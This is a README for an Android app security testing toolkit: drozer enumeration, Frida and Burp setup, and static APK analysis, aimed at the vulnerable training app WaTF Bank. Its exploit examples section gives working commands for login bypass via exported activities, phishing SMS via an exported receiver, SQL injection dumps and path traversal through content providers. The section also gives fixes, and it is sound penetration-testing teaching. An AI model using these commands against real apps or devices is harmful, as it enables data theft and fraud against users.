# MobileP

A small toolkit for Android application security testing: drozer automation, Frida server setup,
Burp certificate installation and offline static analysis of APKs.

> **Authorised testing only.** Use these tools on applications and devices you own or have written
> permission to test. The examples target WaTF Bank (`com.WaTF.WaTFBank`), a deliberately
> vulnerable training app.

## Contents

- [Tools](#tools)
- [Requirements](#requirements)
- [Dynamic testing with drozer](#dynamic-testing-with-drozer)
- [Frida setup](#frida-setup)
- [Burp certificate](#burp-certificate)
- [Static analysis](#static-analysis)
- [drozer exploit examples](#drozer-exploit-examples)
- [Handling output](#handling-output)
- [Troubleshooting](#troubleshooting)

## Tools

| Script | Type | Purpose |
| --- | --- | --- |
| `drozer_setup.py` | Device | Install the drozer agent, start its server, forward the port |
| `drozer_enum.py` | Device | Enumerate an app with drozer and write a report |
| `cert_install.py` | Device | Install the Burp CA as a system certificate |
| `frida_install.sh` | Device | Push and start a `frida-server` matching your Frida client |
| `apk_provenance.py` | Static | Report signing schemes, Play Source Stamp and signer certificate |
| `axml.py` | Static | Decode a binary `AndroidManifest.xml` |
| `manifest_audit.py` | Static | List exported components, deep links and providers |
| `dexstrings.py` | Static | Print every unique string in an APK's DEX files |
| `dexref.py` | Static | Dump calls and strings of matching classes |
| `dexfindstr.py` | Static | Find methods that load a matching string |
| `dexcallers.py` | Static | Find the callers of a method name |
| `apk_decode.py` | Static | Decode selected DEX files to smali with apktool |
| `apk_sast.py` | Static | Decompile with jadx and scan for secrets with trufflehog |
| `xamarin_unpack.py` | Static | Unpack compressed Xamarin / .NET assemblies |

`android_common.py` holds the adb helpers shared by the Python device scripts. Every script
accepts `--help`.

## Requirements

Python 3.9 or later. Most static tools use only the standard library.

| Needed by | Dependency |
| --- | --- |
| Device scripts | `adb`, and an emulator or device with USB debugging enabled |
| `drozer_setup.py`, `drozer_enum.py` | [drozer](https://github.com/ReversecLabs/drozer) on `PATH`, and the drozer agent APK |
| `cert_install.py` | `pip install -r requirements.txt`, Burp Suite, root on the device |
| `frida_install.sh` | bash, root on the device; `curl` and `xz` to download the server; `pip` if Frida is not installed |
| `apk_decode.py` | `apktool` and Java |
| `apk_sast.py` | `jadx` (on `PATH`, `$JADX_BIN` or `~/tools/jadx/bin/jadx`) and `trufflehog` |
| `apk_provenance.py` | `openssl` (optional, for the signer certificate) |

If drozer is installed in WSL, run the drozer scripts from WSL.

## Dynamic testing with drozer

### Quick start

```bash
python3 drozer_setup.py
python3 drozer_enum.py com.WaTF.WaTFBank
```

### `drozer_setup.py`

Installs the agent if it is missing, forwards the port, opens the agent and starts its embedded
server. If the server does not answer, it asks you to switch it on in the app and waits.

| Option | Default | Meaning |
| --- | --- | --- |
| `--adb PATH` | `adb` or `$ADB` | adb binary to use |
| `-s`, `--serial ID` | only device | Device to use when several are attached |
| `--port N` | `31415` | Local forwarded port |
| `--apk PATH` | `D:\tech\tools\burpsuite_config_data\drozer-agent.apk` (`/mnt/d/...` in WSL) | Agent APK |
| `--reinstall` | off | Install the APK again |

### `drozer_enum.py`

```bash
python3 drozer_enum.py com.WaTF.WaTFBank
python3 drozer_enum.py com.WaTF.WaTFBank --start Login    # launch one activity, repeatable
python3 drozer_enum.py com.WaTF.WaTFBank --start-all      # launch every exported activity
```

`--adb`, `--serial` and `--port` work as above. `-o DIR` changes the report directory (default
`reports/`). Each run creates `<package>_<timestamp>/` containing `report.md` and one screenshot
per launched activity.

The report covers these modules:

| Area | Modules |
| --- | --- |
| Package | `app.package.attacksurface`, `app.package.info`, `app.package.manifest` |
| Components | `app.activity.info`, `app.service.info`, `app.broadcast.info`, `app.provider.info` |
| Providers | `app.provider.finduri`, `scanner.provider.finduris`, `scanner.provider.injection`, `scanner.provider.traversal` |

### Automation coverage

| Manual step | Automated | How |
| --- | --- | --- |
| `adb install drozer-agent.apk` | Yes | `drozer_setup.py`, only if missing |
| `adb shell pm list packages` | Yes | `drozer_setup.py` |
| `adb forward tcp:31415 tcp:31415` | Yes | Both drozer scripts |
| Switch "Embedded Server" ON | Yes | `drozer_setup.py`, with a manual fallback |
| `drozer console connect` | No | Scripts run one command per connection |
| Enumeration and provider scanners | Yes | `drozer_enum.py` |
| `app.activity.start` | On request | `--start` or `--start-all` |
| `app.broadcast.send` | No | Manual, because it has side effects |
| Provider queries, SQL injection, service calls, provider writes | No | Manual |

### Manual equivalent

```bash
# setup
adb install /mnt/d/tech/tools/burpsuite_config_data/drozer-agent.apk
adb shell pm list packages | grep com.withsecure.dz   # the package name has no "drozer" in it
# open the drozer app and switch "Embedded Server" ON
adb forward tcp:31415 tcp:31415
drozer console connect

# enumeration, inside the drozer console
run app.package.attacksurface com.WaTF.WaTFBank
run app.activity.info -a com.WaTF.WaTFBank
run app.activity.start --component com.WaTF.WaTFBank com.WaTF.WaTFBank.Login
run scanner.provider.finduris -a com.WaTF.WaTFBank
```

## Frida setup

`frida_install.sh` pushes `frida-server` to the device, starts it and checks the connection. The
server version must match the Frida client, so by default the script reads your client version
and downloads the matching release from GitHub for the device's CPU architecture. If no `frida`
client is found, it installs `frida-tools` with pip, or into `.frida-venv/` next to the script
where pip is externally managed.

```bash
./frida_install.sh                                  # download, push, start, verify
./frida_install.sh --server ./frida-server          # use a binary you already have
./frida_install.sh --serial emulator-5554           # choose a device
./frida_install.sh --push ./a.js --push ./b.js      # also copy files to the device
./frida_install.sh --stop                           # stop frida-server
```

| Option | Default | Meaning |
| --- | --- | --- |
| `--server PATH` | downloaded | Local `frida-server` binary. Its version is not checked |
| `--push PATH` | none | File to copy to the device, repeatable |
| `--remote-dir DIR` | `/data/local/tmp` | Where files go on the device |
| `--serial ID` | only device | Device to use when several are attached |
| `--adb PATH` | `adb` or `$ADB` | adb binary to use |
| `--stop` | off | Stop the running `frida-server` and exit |

Root is detected automatically (root adb shell, `su -c` or `su 0`). It is safe to rerun: a running
server is stopped before the new one is pushed. Once it is running:

```bash
frida-ps -D <serial> -ai                                     # list apps
frida -D <serial> -f com.WaTF.WaTFBank -l path/to/script.js  # start the app with a script
```

`-l` reads the script from your computer, so `--push` is not needed for it. Hook scripts are not
part of this repository.

## Burp certificate

Start Burp on `127.0.0.1:8080`, then:

```bash
python3 cert_install.py
python3 cert_install.py --mount /system --reboot
```

The script downloads the CA from Burp, names it by its `subject_hash_old` value and copies it to
`/system/etc/security/cacerts/` using `su`.

| Option | Default | Meaning |
| --- | --- | --- |
| `--proxy URL` | `http://127.0.0.1:8080` | Burp listener |
| `--outdir DIR` | current directory | Where to save `cacert.der`, `cacert.pem` and `<hash>.0` |
| `--mount` | `/` | `/` for system-as-root devices, `/system` where it is a separate partition |
| `--reboot` | off | Reboot afterwards |
| `--adb`, `-s` | | As for the drozer scripts |

To see which mount point applies:

```bash
adb shell getprop ro.build.version.release
adb shell "mount | grep -E ' /system | / '"
```

Android 14 and later read CA certificates from the conscrypt APEX, so this method is not enough
on those releases.

## Static analysis

These tools work on APK files and need no device. Run them from a bash shell.

### Typical workflow

```bash
# 1. Where did this APK come from?
python3 apk_provenance.py app.apk

# 2. What is exposed?
python3 axml.py app.apk > manifest.txt
python3 manifest_audit.py manifest.txt

# 3. What is in the code?
python3 dexstrings.py app.apk > strings.txt
unzip app.apk 'classes*.dex' -d dex/
python3 dexfindstr.py dex/ 'https?://'
python3 dexcallers.py dex/ loadUrl addJavascriptInterface
python3 dexref.py dex/ 'com/example/LoginActivity'
```

### Notes per tool

**`apk_provenance.py`** (`--json` for machine-readable output) reports which signature blocks are
present. It does **not** verify them. Use `apksigner verify --print-certs app.apk` for that.

**`manifest_audit.py`** does not apply `<application android:permission>` or targetSdk-dependent
export defaults, so confirm each finding in the manifest.

**`dex*.py`** take a directory of `classes*.dex` files. Patterns are regular expressions; class
names use slashes (`com/example/Foo`). `dexcallers.py` matches method names exactly.

**`apk_decode.py`** expects `<root>/<package>/{base.apk,splits/*.apk}`:

```bash
export APK_ROOTS=$PWD/apks          # several roots: separate with ':'
export DECODED_OUT=$PWD/decoded
python3 apk_decode.py com.example.app --class LoginActivity   # only the matching DEX files
python3 apk_decode.py com.example.app --dex classes7.dex
python3 apk_decode.py com.example.app --all                   # large output
```

Without these variables it uses directories under `/mnt/d/hunting/lab-android/`.

**`apk_sast.py`** processes every package directory in `--apks`:

```bash
python3 apk_sast.py --apks apks/ --out analysis/ --workers 2
```

It writes `analysis/sast/<package>.json` and `analysis/SAST_REPORT.md`. Apps that already have a
result are skipped unless `--redo` is given. trufflehog runs with `--no-verification`, so no
secret is sent anywhere and every hit needs manual confirmation. Common library paths are
filtered out.

**`xamarin_unpack.py`** extracts XALZ-compressed assemblies:

```bash
unzip app.apk 'assemblies/*' -d unpacked/
python3 xamarin_unpack.py unpacked/assemblies/assemblies.blob out/
strings -el out/*.bin      # .NET strings are UTF-16LE
```

.NET 8 and later builds keep them in `lib/<abi>/libassembly-store.so` instead.

## drozer exploit examples

Commands starting with `run` go in the drozer console. The others go in a normal shell.

### 1. Exported activities

Goal: open a screen that should only be reachable after login.

```bash
run app.activity.info -a com.WaTF.WaTFBank
run app.activity.start --component com.WaTF.WaTFBank com.WaTF.WaTFBank.Login
# same thing with adb
adb shell am start -n com.WaTF.WaTFBank/.Login
```

`Login` only shows that the launch works. To demonstrate an authentication bypass, start one of
the other exported activities and check whether it shows account data without logging in.

### 2. Exported broadcast receiver (SMS)

Goal: make the app send an SMS with attacker-chosen content.

> This sends a real SMS where the device can. Use an emulator and a number you own.

```bash
run app.broadcast.info -a com.WaTF.WaTFBank -i

run app.broadcast.send --component com.WaTF.WaTFBank com.WaTF.WaTFBank.Receiver --action com.WaTF.WaTFBank.SEND_SMS --extra string tel <your_test_number> --extra string username John --extra string toAccount 1111111111 --extra string amount "1000000. Your account may be at risk! Follow this link example.com"
```

With adb, quote the whole command, or the device shell splits `amount` at the spaces:

```bash
adb shell "am broadcast -a com.WaTF.WaTFBank.SEND_SMS -n com.WaTF.WaTFBank/.Receiver --es tel <your_test_number> --es username John --es toAccount 1111111111 --es amount '1000000. Your account may be at risk! Follow this link example.com'"
```

**Impact:** free text in `amount` turns the bank's SMS into a phishing message.
**Fix:** do not export the receiver (or require a signature permission) and validate `amount` as
a number.

### 3. Content provider: data leak

```bash
run app.provider.info -a com.WaTF.WaTFBank
run app.provider.finduri com.WaTF.WaTFBank
run app.provider.query content://com.WaTF.WaTFBank.FavoriteAccountProvider
```

### 4. Content provider: SQL injection

The app builds roughly `SELECT <projection> FROM favorite_accounts WHERE <selection>`.

```bash
# detect: an SQLite syntax error means the input reaches the query
run app.provider.query content://com.WaTF.WaTFBank.FavoriteAccountProvider --selection "'"

# list tables
run app.provider.query content://com.WaTF.WaTFBank.FavoriteAccountProvider --projection "* FROM SQLITE_MASTER WHERE type='table';--"

# table names with their columns
run app.provider.query content://com.WaTF.WaTFBank.FavoriteAccountProvider --projection "name, sql FROM SQLITE_MASTER WHERE type='table';--"

# dump a table found above
run app.provider.query content://com.WaTF.WaTFBank.FavoriteAccountProvider --projection "* FROM favorite_accounts;--"

# automated checks
run scanner.provider.injection -a com.WaTF.WaTFBank
run scanner.provider.sqltables -a com.WaTF.WaTFBank
```

Quote the projection; `--` comments out the rest of the original query.

**Fix:** do not export the provider, use a projection map with `SQLiteQueryBuilder` strict mode,
and pass values through `selectionArgs`.

### 5. Other components (templates)

Replace the `<...>` parts with names found during enumeration.

```bash
# services
run app.service.info -a com.WaTF.WaTFBank
run app.service.start --component com.WaTF.WaTFBank <service_class>

# write to a provider (changes app data)
run app.provider.columns content://<authority>
run app.provider.insert content://<authority> --string <column> <value>
run app.provider.update content://<authority> --selection "<column>=?" --selection-args <value> --string <column> <new_value>

# read a file through a provider that is open to path traversal
run app.provider.read content://<authority>/../../../../system/etc/hosts

# debuggable and backup flags
run app.package.debuggable -f com.WaTF
run app.package.backup -f com.WaTF
```

## Handling output

Reports, screenshots, decompiled code and `SAST_REPORT.md` can contain personal data or secrets
from the tested app. Keep them out of version control and share them only with people entitled to
see the findings. `.gitignore` covers the default output names, not custom output directories.

## Troubleshooting

| Problem | Fix |
| --- | --- |
| `No device in 'adb devices'` in WSL | Add `--adb "/mnt/c/Program Files/Genymobile/Genymotion/tools/adb.exe"` |
| drozer agent not reachable | Switch "Embedded Server" ON in the drozer app and rerun setup |
| Windows adb works but drozer in WSL cannot connect | Set `networkingMode=mirrored` in `.wslconfig` |
| `<package> is not installed` | Check the exact case with `adb shell pm list packages` |
| `No module named 'OpenSSL'` | `pip install -r requirements.txt` |
| Certificate remount fails | Try the other `--mount` value |
| `frida-ps` hangs or cannot connect | Check that client and server versions match: `frida --version` |
| `frida_install.sh` download fails | Download the release by hand and pass `--server` |
